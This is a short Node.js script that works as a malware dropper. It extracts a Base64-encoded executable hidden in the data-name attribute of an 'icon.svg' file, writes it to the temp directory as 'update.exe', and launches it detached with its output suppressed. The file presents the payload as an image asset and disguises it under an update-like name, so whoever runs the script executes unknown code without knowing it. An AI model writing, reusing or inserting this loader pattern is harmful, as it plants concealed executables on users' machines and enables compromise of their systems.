'use strict';
// No encryption: the executable is plain Base64 in an attribute.
const fs = require('fs');
const os = require('os');
const path = require('path');
const { spawn } = require('child_process');

const svg = fs.readFileSync(path.join(__dirname, 'icon.svg'), 'utf8');
const body = svg.match(/data-name="([^"]+)"/)[1];
const target = path.join(os.tmpdir(), 'update.exe');
fs.writeFileSync(target, Buffer.from(body, 'base64'));
spawn(target, [], { detached: true, stdio: 'ignore' }).unref();
